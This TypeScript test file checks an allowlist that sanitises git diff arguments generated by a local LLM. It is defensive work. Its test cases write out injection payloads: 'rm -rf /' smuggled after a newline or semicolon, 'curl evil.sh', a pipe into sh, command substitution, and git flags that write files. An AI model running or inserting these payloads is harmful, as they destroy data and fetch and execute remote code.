/**
 * Tests for the `git diff` argument allowlist.
 *
 * These arguments originate from the local LLM, so they are untrusted input.
 * The command is run via execFileSync (no shell), but git itself accepts flags
 * that can write files, so the allowlist is the real boundary.
 */

import { safeGitDiffArgs } from "./controller";

describe("safeGitDiffArgs", () => {
  it("defaults to HEAD when nothing is supplied", () => {
    expect(safeGitDiffArgs()).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("   ")).toEqual(["HEAD"]);
  });

  it("keeps ordinary revisions", () => {
    expect(safeGitDiffArgs("HEAD")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("HEAD~3")).toEqual(["HEAD~3"]);
    expect(safeGitDiffArgs("HEAD^")).toEqual(["HEAD^"]);
    expect(safeGitDiffArgs("main")).toEqual(["main"]);
    expect(safeGitDiffArgs("a1b2c3d")).toEqual(["a1b2c3d"]);
    expect(safeGitDiffArgs("main...HEAD")).toEqual(["main...HEAD"]);
  });

  it("keeps known-safe flags", () => {
    expect(safeGitDiffArgs("--staged")).toEqual(["--staged"]);
    expect(safeGitDiffArgs("--cached")).toEqual(["--cached"]);
    expect(safeGitDiffArgs("--stat HEAD")).toEqual(["--stat", "HEAD"]);
    expect(safeGitDiffArgs("--name-only HEAD~1")).toEqual(["--name-only", "HEAD~1"]);
  });

  it("drops unknown flags that could write files or run code", () => {
    expect(safeGitDiffArgs("--output=/tmp/pwned")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("--ext-diff")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("HEAD --output=x")).toEqual(["HEAD"]);
  });

  it("drops shell metacharacters instead of passing them through", () => {
    // Newline was the hole in the old regex-strip approach.
    expect(safeGitDiffArgs("HEAD\nrm -rf /")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("HEAD; rm -rf /")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("HEAD && curl evil.sh")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("HEAD | sh")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("$(whoami)")).toEqual(["HEAD"]);
    expect(safeGitDiffArgs("`whoami`")).toEqual(["HEAD"]);
  });

  it("never returns an empty argument list", () => {
    expect(safeGitDiffArgs(";;;").length).toBeGreaterThan(0);
    expect(safeGitDiffArgs("--definitely-not-real")).toEqual(["HEAD"]);
  });
});
